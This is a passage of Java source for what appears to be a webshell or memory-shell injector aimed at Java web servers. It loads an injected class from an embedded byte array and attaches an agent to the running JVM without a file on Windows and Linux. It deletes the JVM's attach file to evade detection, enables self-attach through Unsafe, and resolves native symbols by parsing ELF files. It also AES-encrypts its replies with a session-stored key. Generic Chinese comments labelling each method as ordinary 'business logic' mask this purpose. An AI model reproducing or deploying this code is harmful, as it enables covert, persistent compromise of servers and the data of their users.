-1, -20, 45, -80, 0, 0, 0, 3, 0, 16, 0, 0, 0, 22, 0, 5, 0, 0, 0, 91, 0, 4, 0, 93, 0, 10, 0, 94, 0, 23, 0, 93, 0, 33, 0, 96, 0, 17, 0, 0, 0, 42, 0, 4, 0, 0, 0, 35, 0, -73, 0, -93, 0, 0, 0, 0, 0, 35, 0, -72, 0, 6, 0, 2, 0, 4, 0, 31, 0, -71, 0, 10, 0, 3, 0, 7, 0, 26, 0, -70, 0, 6, 0, 4, 0, -75, 0, 0, 0, 10, 0, 2, -3, 0, 10, 7, 0, -74, 1, 15, 0, 10, 0, 68, 0, 69, 0, 1, 0, 13, 0, 0, 0, -30, 0, 5, 0, 6, 0, 0, 0, 74, 3, 62, -89, 0, 64, 4, 54, 4, 3, 54, 5, -89, 0, 31, 29, 21, 5, 96, 42, -66, -94, 0, 16, 42, 29, 21, 5, 96, 51, 43, 21, 5, 51, -97, 0, 6, 3, 54, 4, -124, 5, 1, 21, 5, 43, -66, -95, -1, -32, 21, 4, -103, 0, 12, 44, 3, 42, 29, 44, -66, -72, 0, -69, -124, 3, 1, 29, 42, -66, -95, -1, -64, 42, -80, 0, 0, 0, 3, 0, 16, 0, 0, 0, 42, 0, 10, 0, 0, 0, 102, 0, 5, 0, 104, 0, 8, 0, 105, 0, 14, 0, 107, 0, 36, 0, 112, 0, 39, 0, 105, 0, 49, 0, 115, 0, 54, 0, 117, 0, 63, 0, 102, 0, 72, 0, 120, 0, 17, 0, 0, 0, 62, 0, 6, 0, 0, 0, 74, 0, -65, 0, 10, 0, 0, 0, 0, 0, 74, 0, -64, 0, 10, 0, 1, 0, 0, 0, 74, 0, -63, 0, 10, 0, 2, 0, 2, 0, 70, 0, -70, 0, 6, 0, 3, 0, 8, 0, 55, 0, -62, 0, -61, 0, 4, 0, 11, 0, 38, 0, -60, 0, 6, 0, 5, 0, -75, 0, 0, 0, 18, 0, 7, -4, 0, 5, 1, -3, 0, 8, 1, 1, 21, 2, 2, -7, 0, 20, 2, 0, 1, 0, -59, 0, 0, 0, 2, 0, -58};
        Class injector = new MemShell(getClass().getClassLoader()).parse(inject);
        injector.getField("pointerLength").set(null, 8);
        injector.getField("classBody").set(null, classBody2);
        injector.getField("className").set(null, className2);
        if (System.getProperty("os.arch").indexOf(OSInfo.X86) >= 0) {
            injector.getField("pointerLength").set(null, 4);
        }
        Method work = injector.getDeclaredMethod("work", new Class[0]);
        try {
            work.invoke(null, null);
        } catch (InvocationTargetException exception) {
            throw exception.getTargetException();
        }
    }

    /**
     * 处理 doInjectAgentNoFile 业务逻辑。
     *
     * @param className2 className2 参数
     * @param classBody2 classBody2 参数
     * @param antiAgent2 antiAgent2 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void doInjectAgentNoFile(String className2, byte[] classBody2, boolean antiAgent2) throws Exception {
        String os = System.getProperty("os.name").toLowerCase();
        if (os.indexOf("windows") >= 0) {
            try {
                agentForWindow(className2, classBody2, antiAgent2);
            } catch (Throwable throwable) {
                if (throwable instanceof Exception) {
                    throw (Exception) throwable;
                }
                throw new Exception(throwable);
            }
        } else if (os.indexOf("mac") < 0) {
            agentForLinux(className2, classBody2, antiAgent2);
        }
    }

    /**
     * 处理 antiAgentLinux 业务逻辑。
     *
     */
    private void antiAgentLinux() {
        String osInfo = System.getProperty("os.name").toLowerCase();
        if (osInfo.indexOf("linux") >= 0) {
            String fileName = "/tmp/.java_pid" + getCurrentPID();
            new File(fileName).delete();
        }
    }

    /**
     * 处理 doInjectFilter 业务逻辑。
     *
     */
    private void doInjectFilter() {
    }

    /**
     * 获取 getCurrentPID 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private static String getCurrentPID() {
        String name = ManagementFactory.getRuntimeMXBean().getName();
        String pid = name.split(FXMLLoader.RELATIVE_PATH_PREFIX)[0];
        return pid;
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param base64Text base64Text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static byte[] base64decode(String base64Text) throws Exception {
        byte[] result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            Class<?> cls = Class.forName("java.util.Base64");
            Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
            result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, base64Text);
        } else {
            Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
            result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, base64Text);
        }
        return result;
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param content content 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static String base64encode(byte[] content) throws Exception {
        String result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, content);
        } else {
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, content);
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param content content 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static String base64encode(String content) throws Exception {
        String result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, content.getBytes("UTF-8"));
        } else {
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, content.getBytes("UTF-8"));
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 获取 getFileData 相关数据或状态。
     *
     * @param filePath filePath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getFileData(String filePath) throws Exception {
        byte[] fileContent = new byte[0];
        FileInputStream fis = new FileInputStream(new File(filePath));
        byte[] buffer = new byte[10240000];
        while (true) {
            int length = fis.read(buffer);
            if (length > 0) {
                fileContent = mergeBytes(fileContent, Arrays.copyOfRange(buffer, 0, length));
            } else {
                fis.close();
                return fileContent;
            }
        }
    }

    /**
     * 处理 mergeBytes 业务逻辑。
     *
     * @param a a 参数
     * @param b b 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] mergeBytes(byte[] a, byte[] b) throws Exception {
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        output.write(a);
        output.write(b);
        return output.toByteArray();
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                value = base64encode(value);
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        return encrypted;
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 enableAttachSelf 业务逻辑。
     *
     */
    private void enableAttachSelf() {
        try {
            try {
                Field field = Unsafe.class.getDeclaredField("theUnsafe");
                field.setAccessible(true);
                Unsafe unsafe = (Unsafe) field.get(null);
                Class<?> cls = Class.forName("sun.tools.attach.HotSpotVirtualMachine");
                long fieldAddress = unsafe.staticFieldOffset(cls.getDeclaredField("ALLOW_ATTACH_SELF"));
                unsafe.putBoolean(cls, fieldAddress, true);
            } catch (Exception e) {
                throw new AssertionError(e);
            }
        } catch (Throwable th) {
        }
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }

    /**
     * 处理 ELF_ST_TYPE 业务逻辑。
     *
     * @param x x 参数
     * @return 处理后的结果数据
     */
    private static int ELF_ST_TYPE(int x) {
        return x & 15;
    }

    /**
     * 处理 find_symbol 业务逻辑。
     *
     * @param elfpath elfpath 参数
     * @param sym sym 参数
     * @param libbase libbase 参数
     * @return 处理后的结果数据
     * @throws IOException 调用过程中发生业务处理异常时抛出
     */
    static long find_symbol(String elfpath, String sym, long libbase) throws IOException {
        long func_ptr = 0;
        RandomAccessFile fin = new RandomAccessFile(elfpath, "r");
        byte[] e_ident = new byte[16];
        fin.read(e_ident);
        Short.reverseBytes(fin.readShort());
        Short.reverseBytes(fin.readShort());
        Integer.reverseBytes(fin.readInt());
        Long.reverseBytes(fin.readLong());
        Long.reverseBytes(fin.readLong());
        long e_shoff = Long.reverseBytes(fin.readLong());
        Integer.reverseBytes(fin.readInt());
        Short.reverseBytes(fin.readShort());
        Short.reverseBytes(fin.readShort());
        Short.reverseBytes(fin.readShort());
        short e_shentsize = Short.reverseBytes(fin.readShort());
        short e_shnum = Short.reverseBytes(fin.readShort());
        Short.reverseBytes(fin.readShort());
        long sh_offset = 0;
        long sh_size = 0;
        int sh_link = 0;
        long sh_entsize = 0;
        for (int i = 0; i < e_shnum; i++) {
            fin.seek(e_shoff + ((long) (i * 64)));
            Integer.reverseBytes(fin.readInt());
            int sh_type = Integer.reverseBytes(fin.readInt());
            Long.reverseBytes(fin.readLong());
            Long.reverseBytes(fin.readLong());
            sh_offset = Long.reverseBytes(fin.readLong());
            sh_size = Long.reverseBytes(fin.readLong());
            sh_link = Integer.reverseBytes(fin.readInt());
            Integer.reverseBytes(fin.readInt());
            Long.reverseBytes(fin.readLong());
            sh_entsize = Long.reverseBytes(fin.readLong());
            if (sh_type == 11) {
                break;
            }
        }
        int symtab_shdr_sh_link = sh_link;
        long symtab_shdr_sh_size = sh_size;
        long symtab_shdr_sh_entsize = sh_entsize;
        long symtab_shdr_sh_offset = sh_offset;
        fin.seek(e_shoff + ((long) (symtab_shdr_sh_link * e_shentsize)));
        Integer.reverseBytes(fin.readInt());
        Integer.reverseBytes(fin.readInt());
        Long.reverseBytes(fin.readLong());
        Long.reverseBytes(fin.readLong());
        long sh_offset2 = Long.reverseBytes(fin.readLong());
        Long.reverseBytes(fin.readLong());
        Integer.reverseBytes(fin.readInt());
        Integer.reverseBytes(fin.readInt());
        Long.reverseBytes(fin.readLong());
        Long.reverseBytes(fin.readLong());
        long cnt = symtab_shdr_sh_entsize > 0 ? symtab_shdr_sh_size / symtab_shdr_sh_entsize : 0L;
        long j = 0;
        while (true) {
            long i2 = j;
            if (i2 >= cnt) {
                break;
            }
            fin.seek(symtab_shdr_sh_offset + (symtab_shdr_sh_entsize * i2));
            int st_name = Integer.reverseBytes(fin.readInt());
            byte st_info = fin.readByte();
            fin.readByte();
            Short.reverseBytes(fin.readShort());
            long st_value = Long.reverseBytes(fin.readLong());
            Long.reverseBytes(fin.readLong());
            if (st_value != 0 && st_name != 0 && (ELF_ST_TYPE(st_info) == 2 || ELF_ST_TYPE(st_info) == 10)) {
                fin.seek(sh_offset2 + ((long) st_name));
                String name = "";
                while (true) {
                    byte ch = fin.readByte();
                    if (ch == 0) {
                        break;
                    }
                    name = name + ((char) ch);
                }
                if (sym.equals(name)) {
                    func_ptr = libbase + st_value;
                    break;
                }
            }
            j = i2 + 1;
        }
        fin.close();
        return func_ptr;
    }

    /**
     * 处理 detect 业务逻辑。
     *
     * @param className2 className2 参数
     * @return 处理后的结果数据
     */
    private Boolean detect(String className2) {
        try {
            ClassLoader.getSystemClassLoader().loadClass(className2);
            return Boolean.TRUE;
        } catch (ClassNotFoundException e) {
            if (getClass().getResource(className2) != null) {
                return Boolean.TRUE;
            }
            return Boolean.FALSE;
        }
    }
}
